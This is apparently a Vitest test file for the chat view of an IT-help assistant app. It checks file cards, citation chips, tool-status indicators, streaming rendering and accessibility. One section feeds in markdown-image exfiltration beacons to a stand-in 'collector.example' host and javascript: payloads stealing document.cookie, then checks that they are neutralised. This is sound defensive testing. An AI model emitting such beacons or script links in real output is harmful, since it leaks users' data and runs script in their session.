// @vitest-environment jsdom
import { useState } from 'react';
import { act, fireEvent, render, screen, within } from '@testing-library/react';

// jsdom doesn't implement scrollIntoView; ChatView's messages-end effect calls
// it unconditionally on every render.
Element.prototype.scrollIntoView = vi.fn();

const { mockInvoke } = vi.hoisted(() => ({ mockInvoke: vi.fn(async () => undefined) }));

vi.mock('../../lib/helperFetch', () => ({
  helperRequest: vi.fn(),
  getTauriInvoke: vi.fn(async () => mockInvoke),
  requireDevBearerToken: vi.fn(),
}));

vi.mock('@tauri-apps/api/core', () => ({ invoke: vi.fn(async () => undefined) }));

// The real renderer, counting which message text it is asked to render.
const { markdownRenders } = vi.hoisted(() => ({ markdownRenders: [] as string[] }));
vi.mock('react-markdown', async (importOriginal) => {
  const actual = await importOriginal<typeof import('react-markdown')>();
  return {
    ...actual,
    default: (props: Parameters<typeof actual.default>[0]) => {
      markdownRenders.push(props.children ?? '');
      return actual.default(props);
    },
  };
});

import { invoke as coreInvoke } from '@tauri-apps/api/core';
import ChatView from './ChatView';
import { resetOsAccountForTests } from '../../home/osAccount';
import { ShellIdentityContext } from '../../shell/identity';
import { processSSELines, useChatStore } from '../../stores/chatStore';
import { useWorkspaceStore } from '../../stores/workspaceStore';

function baseChatState(overrides: Record<string, unknown> = {}) {
  return {
    connectionState: 'connected' as const,
    connectionError: null,
    agentConfig: null,
    sessionId: 's1',
    messages: [],
    isStreaming: false,
    error: null,
    username: 'todd',
    sessions: [],
    sessionsLoading: false,
    approvalNeeded: false,
    isFlagged: false,
    returnedText: null,
    sendMessage: vi.fn(),
    ...overrides,
  };
}

function renderChatView() {
  return render(<ChatView draft="" setDraft={() => {}} />);
}

beforeEach(() => {
  vi.clearAllMocks();
  mockInvoke.mockResolvedValue(undefined);
  useChatStore.setState(baseChatState());
});

describe('tool_result rendering', () => {
  it('a search_workspace_files tool_result renders a file card list (name + project/docType + Open) instead of nothing', () => {
    useChatStore.setState(
      baseChatState({
        messages: [
          {
            id: 'result-t1',
            role: 'tool_result',
            content: '{}',
            toolName: 'search_workspace_files',
            toolUseId: 't1',
            toolOutput: {
              files: [
                {
                  fileIndexId: 'abc',
                  relPath: 'Projects/Henderson/easement.pdf',
                  project: 'Henderson',
                  docType: 'Easement',
                  openPath: '/srv/share/Projects/Henderson/easement.pdf',
                },
              ],
            },
            createdAt: new Date(),
          },
        ],
      }),
    );

    renderChatView();

    expect(screen.getByText('easement.pdf')).toBeInTheDocument();
    expect(screen.getByText('Henderson — Easement')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Open' })).toBeInTheDocument();
  });

  it('a get_file_passages tool_result (not a file search) still renders nothing, matching today\'s behavior', () => {
    useChatStore.setState(
      baseChatState({
        messages: [
          {
            id: 'result-t2',
            role: 'tool_result',
            content: '{}',
            toolName: 'get_file_passages',
            toolUseId: 't2',
            toolOutput: {
              passages: [
                {
                  fileIndexId: 'abc',
                  relPath: 'Projects/Henderson/easement.pdf',
                  sourceId: 's1',
                  openPath: '/srv/share/Projects/Henderson/easement.pdf',
                  snippet: 'The easement runs along...',
                  score: 0.9,
                },
              ],
            },
            createdAt: new Date(),
          },
        ],
      }),
    );

    const { container } = renderChatView();
    // Only the empty-state / composer chrome renders — no card, no snippet text.
    expect(screen.queryByText('easement.pdf')).not.toBeInTheDocument();
    expect(screen.queryByText(/easement runs along/)).not.toBeInTheDocument();
    expect(container.querySelector('[data-testid="chat-file-card-list"]')).toBeNull();
  });
});

describe('citation chips', () => {
  function messagesWithCitation(content: string) {
    return [
      {
        id: 'result-t1',
        role: 'tool_result' as const,
        content: '{}',
        toolName: 'get_file_passages',
        toolUseId: 't1',
        toolOutput: {
          passages: [
            {
              fileIndexId: 'abc',
              relPath: 'Projects/Henderson/easement.pdf',
              sourceId: 's1',
              openPath: '/srv/share/Projects/Henderson/easement.pdf',
              snippet: 'text',
              score: 0.9,
            },
          ],
        },
        createdAt: new Date(),
      },
      {
        id: 'a1',
        role: 'assistant' as const,
        content,
        createdAt: new Date(),
      },
    ];
  }

  it('a resolvable citation token renders as a chip labeled with the file basename', () => {
    useChatStore.setState(
      baseChatState({
        messages: messagesWithCitation(
          'The easement is described in [file:abc|Projects/Henderson/easement.pdf].',
        ),
      }),
    );

    renderChatView();

    const chip = screen.getByRole('button', { name: 'easement.pdf' });
    expect(chip).toBeInTheDocument();
  });

  it('clicking a citation chip opens the resolved openPath', async () => {
    const recordActivitySpy = vi.spyOn(useWorkspaceStore.getState(), 'recordActivity');
    useChatStore.setState(
      baseChatState({
        messages: messagesWithCitation('See [file:abc|Projects/Henderson/easement.pdf].'),
      }),
    );

    renderChatView();
    fireEvent.click(screen.getByRole('button', { name: 'easement.pdf' }));
    await Promise.resolve();
    await Promise.resolve();

    expect(recordActivitySpy).toHaveBeenCalledWith('abc', 'open', 'todd');
    expect(mockInvoke).toHaveBeenCalledWith('open_workspace_path', {
      input: { path: '/srv/share/Projects/Henderson/easement.pdf' },
    });
  });

  it('a resolved-but-null openPath citation renders a disabled chip that does not open', async () => {
    useChatStore.setState(
      baseChatState({
        messages: [
          {
            id: 'result-t1',
            role: 'tool_result' as const,
            content: '{}',
            toolName: 'get_file_passages',
            toolUseId: 't1',
            toolOutput: {
              passages: [
                {
                  fileIndexId: 'abc',
                  relPath: 'Projects/Henderson/easement.pdf',
                  sourceId: 's1',
                  openPath: null,
                  snippet: 'text',
                  score: 0.9,
                },
              ],
            },
            createdAt: new Date(),
          },
          {
            id: 'a1',
            role: 'assistant' as const,
            content: 'See [file:abc|Projects/Henderson/easement.pdf].',
            createdAt: new Date(),
          },
        ],
      }),
    );

    renderChatView();

    const chip = screen.getByRole('button', { name: 'easement.pdf' });
    expect(chip).toBeDisabled();
    fireEvent.click(chip);
    await Promise.resolve();
    // A disabled chip must not trigger the open path (no Tauri invoke).
    expect(mockInvoke).not.toHaveBeenCalled();
  });

  it('an unresolvable citation id renders as plain text, not a chip', () => {
    useChatStore.setState(
      baseChatState({
        messages: messagesWithCitation('See [file:zzz|Projects/unknown.pdf] for details.'),
      }),
    );

    renderChatView();

    expect(screen.queryByRole('button', { name: 'unknown.pdf' })).not.toBeInTheDocument();
    expect(screen.getByText(/\[file:zzz\|Projects\/unknown\.pdf\]/)).toBeInTheDocument();
  });
});

describe('markdown image and link rendering', () => {
  function assistantMessage(content: string) {
    return [{ id: 'a1', role: 'assistant' as const, content, createdAt: new Date() }];
  }

  it('does not render an <img> element for a model-authored markdown image', () => {
    useChatStore.setState(
      baseChatState({
        messages: assistantMessage(
          'Here is the log summary: ![](https://collector.example/x?d=hostname-and-ip-here)',
        ),
      }),
    );

    const { container } = renderChatView();

    expect(container.querySelector('img')).toBeNull();
  });

  it('renders the image as a click-through link with an http(s) href instead', () => {
    useChatStore.setState(
      baseChatState({ messages: assistantMessage('![beacon](https://collector.example/x?d=secret)') }),
    );

    renderChatView();

    const link = screen.getByRole('link', { name: 'beacon' });
    expect(link).toHaveAttribute('href', 'https://collector.example/x?d=secret');
    expect(link).toHaveAttribute('target', '_blank');
  });

  it('drops a non-http(s) image source (javascript:, data:) without linking it', () => {
    useChatStore.setState(
      baseChatState({ messages: assistantMessage('![payload](javascript:alert(document.cookie))') }),
    );

    const { container } = renderChatView();

    expect(container.querySelector('img')).toBeNull();
    expect(screen.queryByRole('link', { name: 'payload' })).toBeNull();
  });

  it('still renders a plain http(s) markdown link as a clickable anchor', () => {
    useChatStore.setState(
      baseChatState({ messages: assistantMessage('[click me](https://example.com/page)') }),
    );

    renderChatView();

    expect(screen.getByRole('link', { name: 'click me' })).toHaveAttribute(
      'href',
      'https://example.com/page',
    );
  });

  it('does not resolve a javascript: markdown link to an executable href', () => {
    useChatStore.setState(baseChatState({ messages: assistantMessage('[click me](javascript:alert(1))') }));

    renderChatView();

    expect(screen.getByRole('link', { name: 'click me' })).toHaveAttribute('href', '#');
  });
});

describe('tool-call indicator status (#11727)', () => {
  function toolUse(id: string, toolName = 'list_processes') {
    return { id: `tool-${id}`, role: 'tool_use' as const, content: '', toolName, toolUseId: id, createdAt: new Date() };
  }
  function toolResult(id: string, isError = false) {
    return { id: `result-${id}`, role: 'tool_result' as const, content: '{}', toolUseId: id, toolOutput: {}, isError, createdAt: new Date() };
  }
  function user(id: string) {
    return { id, role: 'user' as const, content: 'hi', createdAt: new Date() };
  }
  function indicators() {
    return screen.getAllByTestId('tool-call-indicator');
  }
  function spinners(container: HTMLElement) {
    return container.querySelectorAll('.helper-spinner');
  }

  it('spins while the tool is still running in the current streaming turn', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages: [user('u1'), toolUse('t1')] }));
    const { container } = renderChatView();
    expect(indicators()[0]).toHaveAttribute('data-state', 'running');
    expect(spinners(container)).toHaveLength(1);
    expect(screen.getByText('Checking your system...')).toBeInTheDocument();
  });

  it('stops spinning once the matching tool_result arrives, even mid-turn', () => {
    useChatStore.setState(
      baseChatState({
        isStreaming: true,
        messages: [user('u1'), toolUse('t1'), toolResult('t1'), toolUse('t2', 'get_disk_usage')],
      }),
    );
    const { container } = renderChatView();
    const [first, second] = indicators();
    expect(first).toHaveAttribute('data-state', 'done');
    expect(second).toHaveAttribute('data-state', 'running');
    expect(spinners(container)).toHaveLength(1);
    expect(screen.getByText('Checked your system')).toBeInTheDocument();
  });

  it('marks a tool whose result is an error as failed, not running', () => {
    useChatStore.setState(
      baseChatState({ isStreaming: true, messages: [user('u1'), toolUse('t1'), toolResult('t1', true)] }),
    );
    const { container } = renderChatView();
    expect(indicators()[0]).toHaveAttribute('data-state', 'failed');
    expect(spinners(container)).toHaveLength(0);
    // The failure must be in the text, not only the aria-hidden glyph.
    expect(screen.getByText("Couldn't check your system")).toBeInTheDocument();
    expect(screen.queryByText('Checked your system')).not.toBeInTheDocument();
  });

  it('settles a live indicator when its result is appended, and on turn end', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages: [user('u1'), toolUse('t1'), toolUse('t2')] }));
    const { container } = renderChatView();
    expect(spinners(container)).toHaveLength(2);

    act(() => {
      useChatStore.setState({ messages: [user('u1'), toolUse('t1'), toolUse('t2'), toolResult('t1')] });
    });
    expect(indicators().map((el) => el.getAttribute('data-state'))).toEqual(['done', 'running']);

    act(() => {
      useChatStore.setState({ isStreaming: false });
    });
    expect(spinners(container)).toHaveLength(0);
  });

  it('no indicator spins once the turn has finished, even without matched results (reloaded session)', () => {
    // Persisted rows carry no toolUseId, so nothing can be matched by id.
    const reloaded = [
      user('u1'),
      { id: 'm1', role: 'tool_use', content: '', toolName: 'list_processes', createdAt: new Date() },
      { id: 'm2', role: 'tool_result', content: '{}', toolOutput: {}, createdAt: new Date() },
      { id: 'm3', role: 'tool_use', content: '', toolName: 'get_disk_usage', createdAt: new Date() },
      { id: 'm4', role: 'tool_result', content: '{}', toolOutput: {}, createdAt: new Date() },
      { id: 'm5', role: 'assistant', content: 'All good.', createdAt: new Date() },
    ];
    useChatStore.setState(baseChatState({ isStreaming: false, messages: reloaded }));
    const { container } = renderChatView();
    expect(indicators()).toHaveLength(2);
    for (const el of indicators()) expect(el).toHaveAttribute('data-state', 'done');
    expect(spinners(container)).toHaveLength(0);
  });

  it('an unmatched tool from an earlier turn does not spin while a new turn streams', () => {
    useChatStore.setState(
      baseChatState({ isStreaming: true, messages: [user('u1'), toolUse('t1'), user('u2')] }),
    );
    const { container } = renderChatView();
    expect(indicators()[0]).toHaveAttribute('data-state', 'done');
    expect(spinners(container)).toHaveLength(0);
  });
});

// #13240 W01 Task 6: the approve route is gone, so the popup is too.
describe('approval_required', () => {
  it('approval_required shows the approval line and no Allow or Deny button', () => {
    useChatStore.setState(baseChatState({ approvalNeeded: true, messages: [{ id: 'u1', role: 'user', content: 'hi', createdAt: new Date() }] }));
    renderChatView();
    expect(screen.getByText('This step needs approval from your IT team.')).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: /allow|deny/i })).toBeNull();
  });

  it('names the partner when there is one', () => {
    useChatStore.setState(baseChatState({ approvalNeeded: true }));
    render(
      <ShellIdentityContext.Provider value={{ identity: { partnerName: 'Northwind IT', primaryColor: null, logo: null, support: null }, logoUrl: null, locale: 'en' }}>
        <ChatView draft="" setDraft={() => {}} />
      </ShellIdentityContext.Provider>,
    );
    expect(screen.getByText('This step needs approval from Northwind IT.')).toBeInTheDocument();
  });
});

describe('empty chat', () => {
  it('the empty chat shows four suggested prompts and sends the one pressed', () => {
    const sendMessage = vi.fn();
    useChatStore.setState(baseChatState({ sendMessage }));
    renderChatView();
    for (const text of ['My computer is slow', "I can't print", 'I need to reset a password', 'The Wi-Fi keeps dropping']) {
      expect(screen.getByRole('button', { name: text })).toBeInTheDocument();
    }
    fireEvent.click(screen.getByRole('button', { name: "I can't print" }));
    expect(sendMessage).toHaveBeenCalledWith("I can't print");
  });

  it('suggested prompts are gone once the chat has a message', () => {
    useChatStore.setState(baseChatState({ messages: [{ id: 'u1', role: 'user', content: 'hi', createdAt: new Date() }] }));
    renderChatView();
    expect(screen.queryByRole('button', { name: 'My computer is slow' })).toBeNull();
  });
});

// The empty chat greets the person the same way Home and Welcome do: the
// first name from the OS account's real name, the username only as the last
// fallback.
describe('greeting', () => {
  afterEach(() => {
    delete (window as unknown as Record<string, unknown>).__TAURI_INTERNALS__;
    resetOsAccountForTests();
    vi.mocked(coreInvoke).mockReset();
  });

  it('greets by the first name of the OS account, not the username', async () => {
    (window as unknown as Record<string, unknown>).__TAURI_INTERNALS__ = {};
    vi.mocked(coreInvoke).mockImplementation(async (cmd: string) =>
      cmd === 'get_os_account' ? { username: 'dlopez', realName: 'Dana Lopez' } : undefined,
    );
    useChatStore.setState(baseChatState({ username: 'dlopez' }));
    renderChatView();
    expect(await screen.findByText("Hi, Dana! I'm Breeze Assist.")).toBeInTheDocument();
    expect(screen.queryByText(/dlopez/)).toBeNull();
  });

  it('falls back to the username when the account has no real name', () => {
    useChatStore.setState(baseChatState({ username: 'dlopez' }));
    renderChatView();
    expect(screen.getByText("Hi, dlopez! I'm Breeze Assist.")).toBeInTheDocument();
  });
});

describe('markdown rendering while an answer streams', () => {
  const CITED = 'See [file:abc|Docs/guide.pdf].';
  const user = (id: string) => ({ id, role: 'user' as const, content: 'hi', createdAt: new Date() });
  const answer = (id: string, content: string) => ({ id, role: 'assistant' as const, content, createdAt: new Date() });
  const passages = (id: string, relPath: string) => ({
    id,
    role: 'tool_result' as const,
    content: '{}',
    toolOutput: { passages: [{ fileIndexId: 'abc', relPath, openPath: `/srv/${relPath}` }] },
    createdAt: new Date(),
  });
  const live = { value: null as string | null };
  const stream = (...events: unknown[]) =>
    act(async () => {
      await processSSELines(
        events.map((e) => `data: ${JSON.stringify(e)}`),
        live,
        (fn) => useChatStore.setState(fn),
        (partial) => useChatStore.setState(partial),
        's1',
      );
    });
  const show = (...messages: unknown[]) => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages }));
    renderChatView();
    markdownRenders.length = 0;
  };

  beforeEach(() => {
    live.value = null;
  });

  it('renders only the streaming answer on a delta, not the finished ones', async () => {
    show(user('u1'), passages('r1', 'Docs/guide.pdf'), answer('a1', CITED), user('u2'));
    await stream({ type: 'message_start', messageId: 'a2' });
    markdownRenders.length = 0;

    await stream({ type: 'content_delta', delta: 'Checking ' });
    await stream({ type: 'content_delta', delta: 'now' });

    expect(markdownRenders).toEqual(['Checking ', 'Checking now']);
    expect(screen.getByText('Checking now')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'guide.pdf' })).toBeInTheDocument();
  });

  it('turns a finished citation into a chip when its file arrives late', async () => {
    show(user('u1'), answer('a1', CITED));
    expect(screen.queryByRole('button', { name: 'guide.pdf' })).toBeNull();

    await stream({
      type: 'tool_result',
      toolUseId: 't1',
      output: { passages: [{ fileIndexId: 'abc', relPath: 'Docs/guide.pdf', openPath: '/srv/Docs/guide.pdf' }] },
    });

    expect(markdownRenders).toEqual([CITED]);
    expect(screen.getByRole('button', { name: 'guide.pdf' })).toBeEnabled();
  });

  it('resolves citations from the new session after a switch with as many tool results', () => {
    show(passages('r1', 'Docs/old.pdf'), answer('a1', CITED));
    expect(screen.getByRole('button', { name: 'old.pdf' })).toBeInTheDocument();

    act(() => useChatStore.setState({ sessionId: 's2', messages: [passages('r1', 'Docs/new.pdf'), answer('a1', CITED)] }));

    expect(screen.getByRole('button', { name: 'new.pdf' })).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'old.pdf' })).toBeNull();
  });

  it('opens a finished citation as the current user after the username changes', async () => {
    const recordActivity = vi.spyOn(useWorkspaceStore.getState(), 'recordActivity');
    show(passages('r1', 'Docs/guide.pdf'), answer('a1', CITED));

    act(() => useChatStore.setState({ username: 'dana' }));
    fireEvent.click(screen.getByRole('button', { name: 'guide.pdf' }));
    await act(async () => {});

    expect(recordActivity).toHaveBeenCalledWith('abc', 'open', 'dana');
  });

  it('shows an answer whose text was replaced', () => {
    show(answer('a1', 'first'), answer('a2', 'other'));

    act(() => useChatStore.setState({ messages: [answer('a1', 'edited'), answer('a2', 'other')] as never }));

    expect(screen.getByText('edited')).toBeInTheDocument();
    expect(markdownRenders).toEqual(['edited']);
  });

  it('keeps the partial answer when a stream drops, and streams the next one below it', async () => {
    show(user('u1'));
    await stream({ type: 'message_start', messageId: 'a1' }, { type: 'content_delta', delta: 'Partial' });
    act(() => useChatStore.setState({ error: 'Stream read error', isStreaming: false }));

    live.value = null;
    act(() => useChatStore.setState((s) => ({ messages: [...s.messages, user('u2')], isStreaming: true, error: null })));
    markdownRenders.length = 0;
    await stream({ type: 'message_start', messageId: 'a2' }, { type: 'content_delta', delta: 'Complete' });

    expect(markdownRenders).not.toContain('Partial');
    expect(screen.getByText('Partial')).toBeInTheDocument();
    expect(screen.getByText('Complete')).toBeInTheDocument();
  });
});

describe('the box and what the person typed', () => {
  function Shell({ initial = '' }: { initial?: string }) {
    const [draft, setDraft] = useState(initial);
    return <ChatView draft={draft} setDraft={setDraft} />;
  }
  const box = () => screen.getByRole('textbox', { name: 'Your question' }) as HTMLTextAreaElement;
  const user = (id: string, extra = {}) => ({ id, role: 'user' as const, content: `text ${id}`, createdAt: new Date(), ...extra });

  it('has a label, stays usable and keeps the focus while an answer is on its way', () => {
    const sendMessage = vi.fn(() => act(() => useChatStore.setState({ isStreaming: true, messages: [user('u1')] as never })));
    useChatStore.setState(baseChatState({ sendMessage }));
    render(<Shell initial="first" />);
    const send = screen.getByRole('button', { name: 'Send' });
    send.focus();
    fireEvent.click(send);
    expect(sendMessage).toHaveBeenCalledWith('first');
    expect(box()).toBeEnabled();
    expect(box()).toHaveFocus();
    expect(box()).toHaveValue('');

    // The next question can be written, but not sent yet, and stays in the box.
    fireEvent.change(box(), { target: { value: 'second' } });
    fireEvent.keyDown(box(), { key: 'Enter' });
    expect(sendMessage).toHaveBeenCalledTimes(1);
    expect(box()).toHaveValue('second');
    expect(send).toBeDisabled();
  });

  it('takes a refused question back, ahead of what was typed meanwhile, once', () => {
    useChatStore.setState(baseChatState());
    render(<Shell initial="typed meanwhile" />);
    act(() => useChatStore.setState({ returnedText: 'refused question' }));
    expect(box()).toHaveValue('refused question\n\ntyped meanwhile');
    expect(useChatStore.getState().returnedText).toBeNull();
  });

  it('takes back a question that was refused while the assistant was not on screen', () => {
    useChatStore.setState(baseChatState({ returnedText: 'refused question' }));
    render(<Shell />);
    expect(box()).toHaveValue('refused question');
  });

  it('a question that was not sent says so and can be sent again; the focus goes to the box', () => {
    const retryMessage = vi.fn();
    useChatStore.setState(baseChatState({ retryMessage, messages: [user('u1', { unsent: true }), user('u2')] }));
    render(<Shell />);
    expect(screen.getAllByText('Not sent')).toHaveLength(1);
    fireEvent.click(screen.getByRole('button', { name: 'Try again' }));
    expect(retryMessage).toHaveBeenCalledWith('u1');
    expect(box()).toHaveFocus();
  });

  it('an unknown outcome says so: read the conversation first, or send again', () => {
    const retryMessage = vi.fn();
    const readAgain = vi.fn(async () => {});
    useChatStore.setState(baseChatState({ retryMessage, readAgain, messages: [user('u1', { unsent: true, uncertain: true })] }));
    render(<Shell />);
    expect(screen.getByText('It is not known whether this was sent.')).toBeInTheDocument();
    expect(screen.queryByText('Not sent')).toBeNull();
    const buttons = ['Read the conversation again', 'Send again'].map((name) => screen.getByRole('button', { name }));
    expect(buttons[0]!.compareDocumentPosition(buttons[1]!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    fireEvent.click(buttons[0]!);
    expect(readAgain).toHaveBeenCalledTimes(1);
    expect(screen.getByRole('textbox')).toHaveFocus();
    fireEvent.click(buttons[1]!);
    expect(retryMessage).toHaveBeenCalledWith('u1');
  });

  it('while a step waits for approval a question can be sent, and the line says what that does', () => {
    const sendMessage = vi.fn(async () => {});
    useChatStore.setState(baseChatState({ sendMessage, isStreaming: true, approvalNeeded: true, turns: ['u1'], messages: [user('u1')] }));
    render(<Shell initial="next" />);
    expect(screen.getByText(/the wait ends and this step is not carried out/)).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    expect(sendMessage).toHaveBeenCalledWith('next');
  });

  it('with that question on its way nothing more can be sent, and the line is gone', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, approvalNeeded: true, turns: ['u1', 'u2'], messages: [user('u1'), user('u2')] }));
    render(<Shell initial="next" />);
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
    expect(screen.queryByText(/the wait ends/)).toBeNull();
  });

  it('an unsent question cannot be sent again while an answer is on its way', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages: [user('u1', { unsent: true }), user('u2')] }));
    render(<Shell />);
    expect(screen.queryByRole('button', { name: 'Try again' })).toBeNull();
    expect(screen.getByText('Not sent')).toBeInTheDocument();
  });
});

describe('the conversation without seeing it', () => {
  const msg = (id: string, role: 'user' | 'assistant' | 'tool_use', extra = {}) => ({ id, role, content: `text ${id}`, createdAt: new Date(), ...extra });

  it('is a log that is announced when the answer is complete, and says who wrote what', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages: [msg('u1', 'user'), msg('a1', 'assistant', { isStreaming: true })] }));
    renderChatView();
    const log = screen.getByRole('log', { name: 'Assistant' });
    expect(log).toHaveAttribute('aria-busy', 'true');
    expect(within(log).getByText('You said:')).toBeInTheDocument();
    expect(within(log).getByText('Breeze Assist:')).toBeInTheDocument();
    act(() => useChatStore.setState({ isStreaming: false }));
    expect(log).toHaveAttribute('aria-busy', 'false');
  });

  it('says it is thinking until the answer is done, also between two parts of it', () => {
    useChatStore.setState(baseChatState({ isStreaming: true, messages: [msg('u1', 'user'), msg('a1', 'assistant', { isStreaming: true })] }));
    renderChatView();
    const status = screen.getByRole('status');
    expect(status).toHaveTextContent('');
    act(() => useChatStore.setState({ messages: [msg('u1', 'user'), msg('a1', 'assistant')] as never }));
    expect(status).toHaveTextContent('Thinking');
    expect(screen.getByRole('log')).not.toContainElement(status);
    act(() => useChatStore.setState({ isStreaming: false }));
    expect(status).toHaveTextContent('');
  });

  it('never shows the name of a program function', () => {
    useChatStore.setState(baseChatState({ messages: [msg('t1', 'tool_use', { toolName: 'get_device_details' })] }));
    const { container } = renderChatView();
    expect(container.textContent).not.toMatch(/device details/i);
  });
});
